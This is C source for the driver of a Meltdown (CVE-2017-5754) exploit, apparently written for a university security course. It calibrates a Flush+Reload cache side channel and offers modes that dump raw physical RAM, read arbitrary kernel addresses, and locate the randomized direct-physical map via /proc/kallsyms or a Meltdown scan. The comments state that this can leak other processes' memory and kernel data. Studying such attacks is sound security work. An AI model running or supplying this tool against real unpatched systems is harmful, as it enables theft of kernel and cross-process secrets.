/*
 * main.c - Meltdown Attack Demo Driver
 *
 * CK (march 14): this is the entry point. it does not contain any attack
 * logic itself... all of that lives in meltdown.c, tsx.h, flush_reload.c,
 * and kaslr.c. main.c just wires everything together and provides a
 * command-line interface for running the attack in different modes.
 *
 * every run does two phases regardless of which mode you pick:
 *
 * PHASE 1 - calibration + self-test (always runs):
 *   calibrate_threshold()      - measure actual cache timing on this machine
 *   tsx_available()            - check if TSX/RTM is available via CPUID
 *   selftest_flush_reload()    - verify the side channel works before attacking
 *   if selftest fails: warn the user. attack will likely fail too.
 *
 * PHASE 2 - the actual attack (one of four modes):
 *
 *   --phys (DEFAULT)
 *     read from the linux direct-physical map. this maps all of physical RAM
 *     into kernel virtual space. we find the base via /proc/kallsyms or
 *     meltdown brute force scan, then dump nbytes from physical address 0x0.
 *     this is the "read raw physical RAM" demo.
 *
 *   --kmod
 *     attack the kernel module secret (kmod/secret_target.c must be loaded).
 *     the module puts a known string in kernel .data and exposes its address
 *     via /proc/meltdown_secret. we read the address, attack it, compare
 *     what we recovered against the known value. this is the accuracy test.
 *
 *   --addr 0x<hex>
 *     read from a specific kernel virtual address. combine with --len N
 *     to control how many bytes to read. useful for targeted experiments.
 *
 *   --selftest-only
 *     run phase 1 only (calibration + selftest). no kernel reads.
 *     safe to run on any system to check if the side channel works.
 *
 * additional flags:
 *   --tsx      force TSX mode (skip auto-detection, fail if not available)
 *   --signal   force SIGSEGV mode (slower, for comparison or non-TSX systems)
 *   --threshold N  override the calibrated threshold (useful for debugging)
 *   --len N    read N bytes (default 128)
 */

#include "meltdown.h"
#include "flush_reload.h"
#include "kaslr.h"
#include "tsx.h"

#include <stdio.h>
#include <stdint.h>
#include <stdlib.h>
#include <string.h>
#include <inttypes.h>
#include <time.h>

// =========================================================================
// output formatting helpers
// =========================================================================

// hexdump - print memory in hex + ascii format
//
// CK (march 14): prints 16 bytes per line in this format:
//   <address>: <16 hex bytes> |<16 ascii chars>|
//
// bytes that meltdown could not recover are stored as 0xFF in the buffer.
// we print those as "XX" in the hex column and "." in the ascii column.
// this follows the convention from the meltdown paper's memory dump listings.
//
// the ascii column shows the character if it is printable (0x20-0x7e).
// non-printable bytes and 0xFF bytes show as ".".
// this helps you spot strings in the leaked kernel memory at a glance.
//
// example output line:
//   ffffffff81a34fc0: 48 65 6c 6c 6f XX 57 6f 72 6c 64 XX XX XX XX XX |Hell.Wor ld.....|
static void hexdump(uint64_t addr, const uint8_t *data, size_t len)
{
    size_t i;
    for (i = 0; i < len; i += 16) {
        size_t j;

        printf("%016" PRIx64 ": ", addr + i);

        // hex column - 16 bytes, "XX" for unrecovered bytes
        for (j = 0; j < 16 && (i + j) < len; j++) {
            if (data[i + j] == 0xFF) {
                printf("XX ");
            } else {
                printf("%02x ", data[i + j]);
            }
        }
        // pad if last line has fewer than 16 bytes
        for (; j < 16; j++) printf("   ");

        // ascii column - printable chars or "."
        printf("|");
        for (j = 0; j < 16 && (i + j) < len; j++) {
            uint8_t c = data[i + j];
            printf("%c", (c >= 0x20 && c < 0x7f && c != 0xFF) ? (char)c : '.');
        }
        printf("|\n");
    }
}

// compare_result - compare recovered bytes against known expected bytes
//
// CK (march 14): used in --kmod mode where we know what the secret should be.
// counts three categories:
//   correct  - recovered[i] == expected[i] (attack succeeded for this byte)
//   unknown  - recovered[i] == 0xFF (attack could not recover this byte)
//   wrong    - recovered[i] != expected[i] and != 0xFF (wrong byte recovered)
//
// unknown is not ideal but acceptable... it means the speculation window
// never opened wide enough in MAX_RETRIES attempts. the byte is just not
// recovered, not corrupted. run again and it might succeed.
//
// wrong is bad... it means we recovered a byte value but it was incorrect.
// this indicates noise or threshold problems. with the majority voting
// (CONFIDENCE_THRESHOLD=3) this should be rare.
//
// the final verdict:
//   all correct (or mostly): VULNERABLE, attack works
//   all unknown: KPTI is likely active, nothing leaks
//   mixed: partial leak, might need more retries or faster hardware
static void compare_result(const uint8_t *expected,
                             const uint8_t *recovered,
                             size_t         len)
{
    size_t correct = 0, wrong = 0, unknown = 0;
    size_t i;

    for (i = 0; i < len; i++) {
        if (recovered[i] == 0xFF) {
            unknown++;
        } else if (recovered[i] == expected[i]) {
            correct++;
        } else {
            wrong++;
        }
    }

    printf("  accuracy:  %zu/%zu bytes correct (%.1f%%)\n",
           correct, len,
           (double)correct / (double)len * 100.0);
    printf("  unknown:   %zu bytes (0xFF - race not won)\n", unknown);
    printf("  wrong:     %zu bytes (wrong value recovered)\n", wrong);
    printf("\n");

    if (wrong == 0 && unknown < len / 4) {
        printf("  RESULT: Meltdown successfully leaked kernel memory with high accuracy.\n");
    } else if (correct == 0) {
        printf("  RESULT: NO bytes leaked - KPTI is likely active and working.\n");
    } else {
        printf("  RESULT: Partial leak - race condition sometimes won.\n");
        printf("          increase MAX_RETRIES or run on faster hardware.\n");
    }
}

// =========================================================================
// phase 1: calibration + self-test
// =========================================================================

// run_calibration_and_selftest - always runs before any attack
//
// CK (march 14): we do this on every single run for two reasons:
//
// 1. calibration: we need to know the right hit/miss threshold for THIS
//    machine right now. hardcoded 150 cycles might be wrong in a VM.
//    calibrate_threshold() measures it dynamically. see flush_reload.c.
//
// 2. self-test: before wasting time attacking kernel memory, we verify
//    the side channel actually works. selftest_flush_reload() encodes
//    known values and checks if scan recovers them correctly.
//    if self-test fails, the threshold is probably wrong. we warn the user
//    but continue... they might have manually overridden the threshold.
//
// prints everything to stdout so the user can see what is happening.
// returns the calibrated threshold for use in subsequent attack phases.
static int run_calibration_and_selftest(uint8_t *probe_array)
{
    int threshold;

    printf("=== [1] Calibration + Self-Test ===\n\n");

    // calibrate the hit/miss threshold for this specific machine
    printf("  calibrating cache hit threshold for this machine...\n");
    threshold = calibrate_threshold();
    printf("  calibrated threshold: %d cycles\n", threshold);
    printf("  (default was %d cycles)\n\n", CACHE_HIT_THRESHOLD_DEFAULT);

    // check TSX availability via CPUID
    // this determines which exception suppression path we will use
    printf("  TSX (Intel RTM) available: %s\n",
           tsx_available() ? "YES - will use TSX exception suppression (fast)"
                           : "NO  - will use SIGSEGV handler (slower)");
    printf("\n");

    // run the side channel self-test with user-space values we know
    printf("  running Flush+Reload self-test...\n");
    if (selftest_flush_reload(probe_array, threshold)) {
        printf("  [PASS] side channel working correctly\n");
    } else {
        printf("  [FAIL] side channel not working\n");
        printf("         try adjusting threshold manually with --threshold <cycles>\n");
        printf("         or check if you are in a VM with rdtsc interception\n");
    }
    printf("\n");

    return threshold;
}

// =========================================================================
// mode: --kmod (ground truth accuracy test using kernel module)
// =========================================================================

// run_kmod_mode - attack the kernel module secret for accuracy measurement
//
// CK (march 14): this is the "scientific experiment" mode. the problem with
// attacking random kernel memory is that you cannot verify the result...
// you do not know what should be there. the kernel module (secret_target.c)
// fixes this by placing a KNOWN string in kernel memory and telling us
// its exact virtual address via /proc/meltdown_secret.
//
// workflow:
//   1. open /proc/meltdown_secret (provided by the loaded kernel module)
//   2. parse addr=, len=, secret= lines from it
//   3. attack addr for len bytes using meltdown_read_buffer()
//   4. compare recovered bytes against the known secret string
//   5. print accuracy report and hex dump comparison
//
// /proc/meltdown_secret format:
//   addr=0xffffffffXXXXXXXX    <- kernel virtual address of the secret
//   len=56                     <- length in bytes
//   secret=MELTDOWN_SECRET_... <- the actual secret string for comparison
//
// if /proc/meltdown_secret cannot be opened, the kernel module is not loaded.
// print instructions and return.
static void run_kmod_mode(uint8_t *probe_array, meltdown_mode_t mode, int threshold)
{
    FILE    *f;
    uint64_t secret_addr = 0;
    size_t   secret_len  = 0;
    char     secret_str[256] = {0};
    uint8_t *recovered;
    meltdown_stats_t stats;

    printf("=== [2] Kernel Module Target (ground-truth accuracy test) ===\n\n");

    f = fopen("/proc/meltdown_secret", "r");
    if (!f) {
        printf("  ERROR: cannot open /proc/meltdown_secret\n");
        printf("  make sure the kernel module is loaded:\n");
        printf("    sudo insmod kmod/secret_target.ko\n\n");
        return;
    }

    // parse the three lines from /proc/meltdown_secret
    {
        char line[256];
        while (fgets(line, sizeof(line), f)) {
            if (strncmp(line, "addr=", 5) == 0) {
                // strtoull parses the hex address after "addr="
                secret_addr = (uint64_t)strtoull(line + 5, NULL, 16);
            } else if (strncmp(line, "len=", 4) == 0) {
                secret_len = (size_t)strtoull(line + 4, NULL, 10);
            } else if (strncmp(line, "secret=", 7) == 0) {
                // copy the secret string, strip trailing newline
                size_t slen = strlen(line + 7);
                if (slen > 0 && line[7 + slen - 1] == '\n') slen--;
                if (slen >= sizeof(secret_str)) slen = sizeof(secret_str) - 1;
                memcpy(secret_str, line + 7, slen);
                secret_str[slen] = '\0';
            }
        }
    }
    fclose(f);

    if (secret_addr == 0 || secret_len == 0) {
        printf("  ERROR: could not parse /proc/meltdown_secret\n\n");
        return;
    }

    printf("  target:   0x%016" PRIx64 "\n", secret_addr);
    printf("  length:   %zu bytes\n",         secret_len);
    printf("  expected: %s\n\n",               secret_str);

    recovered = (uint8_t *)malloc(secret_len + 1);
    if (!recovered) return;
    memset(recovered, 0xFF, secret_len + 1);   // pre-fill with 0xFF = unknown

    // THE ATTACK
    printf("  attacking...\n");
    meltdown_read_buffer(secret_addr, recovered, secret_len,
                          probe_array, mode, threshold, &stats);

    recovered[secret_len] = '\0';   // null terminate for printing as string

    // print recovered string (? for bytes we could not recover)
    printf("\n  recovered: ");
    for (size_t i = 0; i < secret_len; i++) {
        uint8_t c = recovered[i];
        printf("%c", (c >= 0x20 && c < 0x7f && c != 0xFF) ? (char)c : '?');
    }
    printf("\n  expected:  %s\n\n", secret_str);

    meltdown_print_stats(&stats);
    printf("\n");

    compare_result((const uint8_t *)secret_str, recovered, secret_len);

    // show side by side hex dumps for detailed comparison
    printf("\n  hex dump (expected):\n");
    hexdump(secret_addr, (const uint8_t *)secret_str, secret_len);
    printf("\n  hex dump (recovered):\n");
    hexdump(secret_addr, recovered, secret_len);

    free(recovered);
    printf("\n");
}

// =========================================================================
// mode: --phys (physical memory dump via direct-physical map)
// =========================================================================

// run_phys_mode - dump physical memory via the linux direct-physical map
//
// CK (march 14): this is the default mode and the most dramatic demo.
// the linux kernel maintains a mapping of ALL physical RAM in its virtual
// address space called the direct-physical map. physical address 0x0 maps
// to (base + 0x0), physical 0x1000 maps to (base + 0x1000), etc.
//
// by reading from this region via meltdown, we can read ARBITRARY physical
// RAM. this includes: other processes' memory, kernel data structures,
// disk page cache, anything currently in physical RAM.
//
// we read from physical address 0x0 (the very start of RAM). on x86 systems
// this region contains BIOS/UEFI data, interrupt descriptor tables, and other
// low-level system data. it is always populated and readable.
//
// KASLR bypass: we try /proc/kallsyms first (fast, returns page_offset_base
// directly). if that fails (kptr_restrict blocks it), we brute force scan
// using meltdown itself to find the randomized base address.
//
// output:
//   if bytes_succeeded > 0: system is VULNERABLE. print hex dump of leaked bytes.
//   if bytes_succeeded == 0: KPTI is likely active. all reads returned 0xFF.
static void run_phys_mode(uint8_t *probe_array, meltdown_mode_t mode,
                           int threshold, size_t nbytes)
{
    uint64_t base;
    uint8_t *output;
    meltdown_stats_t stats;

    printf("=== [3] Physical Memory Dump ===\n\n");

    // locate the direct-physical map base
    // try /proc/kallsyms first (instant), fall back to meltdown scan
    printf("  locating direct-physical map...\n");
    base = kaslr_read_from_kallsyms();
    if (base != 0) {
        printf("  found via /proc/kallsyms: 0x%016" PRIx64 "\n\n", base);
    } else {
        printf("  /proc/kallsyms unavailable - scanning with Meltdown...\n");
        base = kaslr_find_direct_map(probe_array);
        if (base == 0) {
            printf("  could not find direct-physical map.\n");
            printf("  system is likely patched (KPTI active).\n\n");
            return;
        }
    }

    output = (uint8_t *)malloc(nbytes);
    if (!output) return;
    memset(output, 0xFF, nbytes);

    printf("  reading %zu bytes from physical address 0x0\n", nbytes);
    printf("  (kernel virtual: 0x%016" PRIx64 ")\n\n", base);

    meltdown_read_buffer(base, output, nbytes, probe_array, mode, threshold, &stats);

    printf("\n");
    meltdown_print_stats(&stats);
    printf("\n");

    if (stats.bytes_succeeded > 0) {
        printf("  *** VULNERABLE - kernel memory leaked ***\n\n");
        hexdump(base, output, nbytes);
    } else {
        printf("  *** NOT VULNERABLE - all bytes returned 0xFF ***\n");
        printf("  KPTI is active or the direct-physical map base is wrong.\n");
    }

    free(output);
    printf("\n");
}

// =========================================================================
// mode: --addr (read from a specific kernel virtual address)
// =========================================================================

// run_addr_mode - read nbytes from a user-specified kernel virtual address
//
// CK (march 14): useful for targeted experiments. you specify the exact
// kernel virtual address to read from. combine with --len to control size.
// use this to attack specific kernel data structures if you know their address
// (e.g., from /proc/kallsyms if kptr_restrict=0).
static void run_addr_mode(uint8_t *probe_array, meltdown_mode_t mode,
                           int threshold, uint64_t addr, size_t nbytes)
{
    uint8_t *output;
    meltdown_stats_t stats;

    printf("=== Reading 0x%016" PRIx64 " (%zu bytes) ===\n\n", addr, nbytes);

    output = (uint8_t *)malloc(nbytes);
    if (!output) return;
    memset(output, 0xFF, nbytes);

    meltdown_read_buffer(addr, output, nbytes, probe_array, mode, threshold, &stats);

    printf("\n");
    meltdown_print_stats(&stats);
    printf("\n");

    hexdump(addr, output, nbytes);

    free(output);
    printf("\n");
}

// =========================================================================
// usage and main
// =========================================================================

static void usage(const char *prog)
{
    printf("Meltdown - usage:\n\n");
    printf("  %s                       selftest + physical memory dump\n",      prog);
    printf("  %s --kmod                attack kernel module secret\n",           prog);
    printf("  %s --phys [--len N]      dump N bytes of physical memory\n",       prog);
    printf("  %s --addr 0x<hex>        read from specific kernel address\n",     prog);
    printf("  %s --selftest-only       calibration + side channel test only\n",  prog);
    printf("  %s --tsx                 force TSX mode\n",                        prog);
    printf("  %s --signal              force SIGSEGV mode\n",                    prog);
    printf("  %s --threshold N         override calibrated threshold\n",         prog);
}

// main - parse args, run calibration, dispatch to attack mode
//
// CK (march 14): argument parsing is straightforward. we walk argv[] comparing
// each string. flags that take a value (--addr, --len, --threshold) consume
// the next argv element with argv[++i].
//
// srand(time(NULL)) seeds the random number generator used in Fisher-Yates
// shuffle inside scan_probe_array_thresh(). we need different random orders
// on each run so the prefetcher cannot learn a pattern across runs.
//
// meltdown_init() allocates the 1MB probe array and installs the SIGSEGV
// handler. if it fails (mmap error), we cannot proceed.
//
// then: phase 1 always (calibrate + selftest), phase 2 based on flags.
// meltdown_cleanup() frees the probe array on exit.
int main(int argc, char *argv[])
{
    uint8_t        *probe_array;
    int             threshold;
    meltdown_mode_t mode               = MODE_AUTO;
    int             selftest_only      = 0;
    int             kmod_mode          = 0;
    int             phys_mode          = 1;   // default mode
    int             addr_mode          = 0;
    uint64_t        target_addr        = 0;
    size_t          nbytes             = 128;
    int             threshold_override = 0;
    int             i;

    printf("Meltdown - Educational Implementation\n");
    printf("CVE-2017-5754 - Lipp et al., USENIX Security 2018\n");
    printf("SIL765: Networks & System Security - 2025MCS2098 + 2025MCS2117\n");
    printf("=========================================================\n\n");

    // parse command line arguments
    for (i = 1; i < argc; i++) {
        if (strcmp(argv[i], "--selftest-only") == 0) {
            selftest_only = 1;
        } else if (strcmp(argv[i], "--kmod") == 0) {
            kmod_mode = 1; phys_mode = 0;
        } else if (strcmp(argv[i], "--phys") == 0) {
            phys_mode = 1; kmod_mode = 0;
        } else if (strcmp(argv[i], "--addr") == 0 && i + 1 < argc) {
            // strtoull with base 16 parses the hex address string
            target_addr = (uint64_t)strtoull(argv[++i], NULL, 16);
            addr_mode = 1; phys_mode = 0;
        } else if (strcmp(argv[i], "--len") == 0 && i + 1 < argc) {
            nbytes = (size_t)strtoull(argv[++i], NULL, 10);
        } else if (strcmp(argv[i], "--tsx") == 0) {
            mode = MODE_TSX;
        } else if (strcmp(argv[i], "--signal") == 0) {
            mode = MODE_SIGNAL;
        } else if (strcmp(argv[i], "--threshold") == 0 && i + 1 < argc) {
            threshold_override = (int)strtol(argv[++i], NULL, 10);
        } else if (strcmp(argv[i], "--help") == 0 || strcmp(argv[i], "-h") == 0) {
            usage(argv[0]); return 0;
        } else {
            fprintf(stderr, "unknown argument: %s\n", argv[i]);
            usage(argv[0]); return 1;
        }
    }

    // seed rng for fisher-yates shuffle in scan_probe_array_thresh()
    srand((unsigned int)time(NULL));

    // allocate probe array and install sigsegv handler
    probe_array = meltdown_init();
    if (!probe_array) {
        fprintf(stderr, "init failed\n");
        return 1;
    }

    // PHASE 1: always calibrate + selftest before anything else
    threshold = run_calibration_and_selftest(probe_array);

    // allow manual override of calibrated threshold for debugging
    if (threshold_override > 0) {
        printf("  threshold overridden to %d cycles\n\n", threshold_override);
        threshold = threshold_override;
    }

    // PHASE 2: run the selected attack mode
    if (!selftest_only) {
        if (kmod_mode) {
            run_kmod_mode(probe_array, mode, threshold);
        } else if (addr_mode) {
            run_addr_mode(probe_array, mode, threshold, target_addr, nbytes);
        } else if (phys_mode) {
            run_phys_mode(probe_array, mode, threshold, nbytes);
        }
    }

    meltdown_cleanup(probe_array);
    return 0;
}